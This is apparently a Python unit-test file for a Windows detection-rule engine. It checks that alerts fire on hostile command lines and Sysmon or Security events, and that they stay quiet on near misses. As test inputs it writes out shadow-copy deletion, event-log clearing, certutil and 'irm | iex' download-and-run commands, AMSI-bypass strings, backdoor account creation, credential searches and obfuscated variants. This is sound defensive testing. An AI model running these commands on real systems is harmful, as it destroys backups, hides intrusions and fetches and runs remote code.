"""Every built-in rule: fires on what the collectors produce, stays quiet on
near misses, and is not silenced by a trivial change to the command."""
import unittest
from unittest.mock import patch

import collector
import rules
import database as db
from detect_support import (DetectionTestCase, forwarded, local_event, local_sysmon, process, syslog)


def failed_logon(user, ip="203.0.113.9"):
    return forwarded("Security", 4625, TargetUserName=user, SubjectUserName="-", IpAddress=ip)


class SysmonEventsFromBothCollectors(DetectionTestCase):
    def test_lsass_access(self):
        def access(mask, target=r"C:\Windows\System32\lsass.exe", source=r"C:\tmp\pd.exe"):
            return (forwarded("Sysmon", 10, SourceImage=source, TargetImage=target, GrantedAccess=mask),
                    local_sysmon(10, f"SourceImage: {source}\r\nTargetImage: {target}\r\nGrantedAccess: {mask}\r\n"))
        for event in access("0x1010") + access("0x1FFFFF"):
            self.assertFires("Suspicious LSASS Access", event)
        # 0x101000 is a harmless query right that merely starts with "0x1010";
        # lsass opening another process is not somebody opening lsass.
        for event in access("0x101000") + access("0x1FFFFF", target=r"C:\a.exe",
                                                 source=r"C:\Windows\System32\lsass.exe"):
            self.assertSilent("Suspicious LSASS Access", event)

    def test_process_injection(self):
        self.assertFires("Process Injection", forwarded("Sysmon", 8, SourceImage="a.exe", TargetImage="b.exe"))
        self.assertFires("Process Injection", local_sysmon(8, "SourceImage: a.exe\nTargetImage: b.exe\n"))

    def test_dns_tunneling_label_and_volume(self):
        name = "x" * 40 + ".example.com"
        self.assertFires("Suspicious Query Pattern", forwarded("Sysmon", 22, Image="a.exe", QueryName=name))
        self.assertFires("Suspicious Query Pattern", local_sysmon(22, f"QueryName: {name}\nImage: a.exe\n"))
        query = forwarded("Sysmon", 22, Image="a.exe", QueryName="www.example.com")
        query["host"] = "other"
        self.assertSilent("DNS Tunneling", *[query] * 29)
        self.assertFires("High Query Volume", query)


class CommandVariants(DetectionTestCase):
    """The same command, spelled the way Windows logs it or a caller varies it."""

    def check(self, rule, *commands, **kwargs):
        for command in commands:
            with self.subTest(rule=rule, command=command):
                self.assertFires(rule, process(command, **kwargs))

    def test_shadow_copies(self):
        self.check("Shadow Copy", "vssadmin delete shadows /all",
                   r'"C:\Windows\system32\vssadmin.exe" delete shadows /all /quiet',
                   "vssadmin.exe  Delete   Shadows /All", 'cmd /c v^ssadmin d""elete shadows',
                   "wmic.exe shadowcopy delete", 'wmic shadowcopy where "ID=1" delete',
                   "wbadmin.exe delete catalog -quiet", "bcdedit.exe /set {default} recoveryenabled no")

    def test_suspicious_process(self):
        self.check("Suspicious Process Execution", "net user eve P@ss /add", "net.exe user eve P@ss /add",
                   r"C:\Windows\system32\net1 user eve P@ss /add", "whoami.exe /all", '"whoami"  /all',
                   "certutil.exe -urlcache -split -f http://x/a", "certutil -split -f -urlcache http://x/a",
                   "certutil /urlcache /f http://x/a")

    def test_indicator_removal(self):
        self.check("Indicator Removal", r'"C:\Windows\System32\wevtutil.exe" cl Security', "wevtutil  cl  System",
                   r"cmd /c del /q C:\logs\*.log", r"powershell Remove-Item -Force C:\logs\*.log")

    def test_registry_run_keys(self):
        run = r"HKCU\Software\Microsoft\Windows\CurrentVersion"
        self.check("Registry Run Key", rf'"C:\Windows\system32\reg.exe" add {run}\Run /v a /d b',
                   rf"reg  add {run}\RunOnce /v a", rf'r^eg add "{run}\Run"',
                   r"powershell Set-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run a b",
                   r"powershell New-ItemProperty -Path HKCU:/Software/Microsoft/Windows/CurrentVersion/Run -Name a")
        self.assertSilent("Registry Run Key",
                          process(r"reg add HKCU\Software\Demo /v a /d C:\Windows\System32\rundll32.exe"))

    def test_lateral_movement_and_wmi(self):
        self.check("Remote Service Execution", r"copy a.exe \\srv01\admin$\a.exe", r"sc.exe \\srv01 create x",
                   r'"C:\Windows\System32\sc.exe" \\srv01 start x', r"C:\Windows\PSEXESVC.exe")
        self.check("Living-off-the-Land", 'wmic /node:10.0.0.5 process call create "calc"',
                   "wmic.exe process call create calc")

    def test_credential_search(self):
        self.check("Unsecured Credential Search", "findstr /si password *.txt", "findstr /S /I /M password *.xml",
                   'findstr.exe /si "password" *.ini', "cmdkey.exe /list")

    def test_powershell_arguments(self):
        self.check("Suspicious PowerShell", "powershell -ec SQBFAFgA", "powershell /enc SQBFAFgA",
                   "powershell -EnCo SQBFAFgA", "powershell -w 1 -c x", "powershell -exec bypass -f a.ps1",
                   "powershell -ep   bypass -f a.ps1", "powershell -c irm http://x | iex",
                   "powershell -c iex (irm http://x)", "powershell -c i`ex $x", "p^owershell -enc SQBFAFgA",
                   "pwsh.exe -enc SQBFAFgA")
        self.assertSilent("Suspicious PowerShell", process("powershell -File C:\\scripts\\backup.ps1"))
        self.check("PowerShell Downgrade", "powershell -v 2 -c x", "powershell -ver 2.0 -c x",
                   'powershell -version "2" -c x', "powershell /version 2 -c x")
        self.check("AMSI Bypass", "powershell -c [Ref].Assembly.GetType('x.Am'+'siUt'+'ils')",
                   "powershell -c [x.'am`siInit`Failed']")

    def test_discovery_burst_counts_programs_run_by_full_path(self):
        self.assertFires("Discovery Command Burst",
                         *[process(c) for c in (r'"C:\Windows\system32\ipconfig.exe" /all', "arp.exe  -a",
                                                "net.exe user", "route.exe print")])

    def test_order_matters_so_unrelated_words_do_not_match(self):
        self.assertSilent("Suspicious Process Execution", process("tool /add net user"))


class Masquerading(DetectionTestCase):
    def test_wrong_folder_fires_whatever_else_the_event_mentions(self):
        for kwargs in (dict(parent=r"C:\Windows\System32\cmd.exe"), {}):
            self.assertFires("Process Masquerading", process(
                r"svchost.exe C:\Windows\System32\x", image=r"C:\Users\Public\svchost.exe", **kwargs))
        self.assertFires("Process Masquerading", process("x", image=r"C:\Users\bob\System32\lsass.exe"))
        self.assertFires("Process Masquerading", process(
            r"x | Image=C:\Windows\System32\svchost.exe", image=r"C:\Temp\svchost.exe"))
        self.assertFires("Process Masquerading", local_sysmon(
            1, "Image: C:\\Temp\\lsass.exe\nCommandLine: C:\\Windows\\System32\\a\nUser: LAB\\bob\n"))

    def test_naming_a_system_process_is_not_masquerading(self):
        self.assertSilent("Process Masquerading", process("procdump -ma lsass.exe out.dmp", image=r"C:\t\procdump.exe"))
        self.assertSilent("Process Masquerading", process("svchost.exe", image=r"C:\Windows\SysWOW64\svchost.exe"))
        self.assertSilent("Process Masquerading", process("x", image=r"C:\tools\notsvchost.exe"))

    def test_event_without_a_process_field_is_judged_by_its_text(self):
        event = {**process("x"), "message": r"C:\Temp\svchost.exe -k a"}
        self.assertFires("Process Masquerading", event)


class OfficeChild(DetectionTestCase):
    WORD = r"C:\Program Files\Microsoft Office\root\WINWORD.EXE"

    def test_fake_parent_in_the_command_line_does_not_hide_the_real_one(self):
        self.assertFires("Office -> Shell", process("cmd.exe /c calc & rem parentimage=x", parent=self.WORD))

    def test_native_4688_creator_process(self):
        text = ("Process Information:\r\n\tNew Process Name:\tC:\\Windows\\System32\\cmd.exe\r\n"
                f"\tCreator Process Name:\t{self.WORD}\r\n\tProcess Command Line:\tcmd.exe /c calc\r\n")
        self.assertFires("Office -> Shell", local_event(4688, ["S", "bob"], text))
        self.assertSilent("Office -> Shell", process("cmd.exe /c calc"))


class LogonCounting(DetectionTestCase):
    def test_changing_the_case_or_form_of_the_name_does_not_reset_the_count(self):
        names = ["bob", "BOB", "Bob ", "LAB\\bob", "bob@lab.local"]
        self.assertFires("Failed Logons (User)", *[failed_logon(n, "") for n in names])

    def test_names_outside_ascii_are_counted_too(self):
        self.assertFires("Brute Force", *[
            forwarded("Security", 4625, TargetUserName=n) for n in ("Özge", "ÖZGE", "özge", r"LAB\Özge", "ÖzGe")])

    def test_one_account_in_several_spellings_is_not_a_spray(self):
        self.assertSilent("Password Spray", *[failed_logon(n) for n in ("bob", "BOB", "Bob", "bOB")])

    def test_events_without_a_name_are_not_one_user(self):
        self.assertSilent("Failed Logons (User)", *[failed_logon("", f"198.51.100.{i}") for i in range(6)])

    def test_mapped_ipv6_and_ipv4_are_one_source(self):
        ips = ["203.0.113.9", "::ffff:203.0.113.9"] * 3
        self.assertFires("Failed Logons (Source IP)", *[failed_logon(f"u{i}", ip) for i, ip in enumerate(ips)])

    def test_threshold_is_still_five(self):
        self.assertSilent("Brute Force", *[failed_logon("bob")] * 4)
        self.assertFires("Brute Force", failed_logon("bob"))

    def test_spray_description_stays_bounded(self):
        alerts = self.feed(*[failed_logon(f"user{i:03d}") for i in range(60)])
        spray = next(a for a in alerts if "Password Spray" in a["rule_name"])
        self.assertIn("60 different accounts", spray["description"])
        self.assertLess(len(spray["description"]), 400)

    def test_kerberoasting_ignores_aes_tickets_of_a_user_called_marc4(self):
        def ticket(user, enc):
            return forwarded("Security", 4769, TargetUserName=user, TicketEncryptionType=enc)
        self.assertSilent("Kerberoasting", *[ticket("marc4", "0x12")] * 4)
        self.assertFires("Kerberoasting", ticket("bob", "0x17"), ticket("BOB", "0x17"), ticket("bob", "0x17"))


if __name__ == "__main__":
    unittest.main()
